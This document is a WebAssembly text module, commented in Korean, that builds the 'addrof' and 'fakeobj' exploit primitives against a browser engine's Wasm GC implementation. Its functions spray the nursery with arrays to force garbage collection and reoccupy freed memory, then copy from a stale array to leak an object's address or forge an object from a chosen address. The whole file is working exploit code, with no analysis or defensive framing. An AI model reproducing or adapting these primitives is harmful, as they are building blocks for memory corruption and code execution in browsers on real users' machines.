(module
  (type $int_arr (array (mut i64)))
  (type $ref_arr (array (mut anyref)))

  ;; obj 로 채운 anyref 배열을 N 개 만든다. 너서리를 채워 마이너 GC 를 유발한다.
  (func $spray_obj (param $n i32) (param $obj externref)
    (local $i i32)
    (loop $loop
      (drop (array.new $ref_arr (any.convert_extern (local.get $obj)) (i32.const 32)))
      (local.set $i (i32.add (local.get $i) (i32.const 1)))
      (br_if $loop (i32.lt_u (local.get $i) (local.get $n)))))

  ;; addr 로 채운 i64 배열을 N 개 만든다.
  (func $spray_addr (param $n i32) (param $addr i64)
    (local $i i32)
    (loop $loop
      (drop (array.new $int_arr (local.get $addr) (i32.const 32)))
      (local.set $i (i32.add (local.get $i) (i32.const 1)))
      (br_if $loop (i32.lt_u (local.get $i) (local.get $n)))))

  ;; anyref -> i64 재해석. obj 의 주소를 유출한다.
  (func (export "addrof") (param $do i32) (param $obj externref) (result i64)
    (local $src (ref $int_arr)) (local $dst (ref $int_arr)) (local $res i64)
    (if (i32.eqz (local.get $do)) (then (return (i64.const 0))))

    (local.set $src (array.new $int_arr (i64.const 0) (i32.const 32)))
    (array.set $int_arr (local.get $src) (i32.const 0) (i64.const 0)) ;; OOL 백킹 강제

    (call $spray_obj (i32.const 10000) (local.get $obj))             ;; GC + 재점유

    (local.set $dst (array.new $int_arr (i64.const 0) (i32.const 32)))
    (array.copy $int_arr $int_arr
      (local.get $dst) (i32.const 0) (local.get $src) (i32.const 0) (i32.const 32))

    (local.set $res (array.get $int_arr (local.get $dst) (i32.const 31)))
    (if (i32.and (i64.lt_u (local.get $res) (i64.const 0x800000000000))
                 (i64.eqz (i64.and (local.get $res) (i64.const 7))))
      (then (return (local.get $res))))
    (i64.const 0))

  ;; i64 -> anyref 재해석. addr 를 객체로 위조한다.
  (func (export "fakeobj") (param $do i32) (param $addr i64) (result anyref)
    (local $src (ref $ref_arr)) (local $dst (ref $ref_arr)) (local $res anyref)
    (if (i32.eqz (local.get $do)) (then (return (ref.null any))))

    (local.set $src (array.new $ref_arr (ref.null any) (i32.const 32)))
    (array.set $ref_arr (local.get $src) (i32.const 0) (ref.i31 (i32.const 0)))

    (call $spray_addr (i32.const 10000) (local.get $addr))

    (local.set $dst (array.new $ref_arr (ref.null any) (i32.const 32)))
    (array.copy $ref_arr $ref_arr
      (local.get $dst) (i32.const 0) (local.get $src) (i32.const 0) (i32.const 32))

    (local.set $res (array.get $ref_arr (local.get $dst) (i32.const 31)))
    (if (i32.eqz (ref.is_null (local.get $res))) (then (return (local.get $res))))
    (ref.null any)))
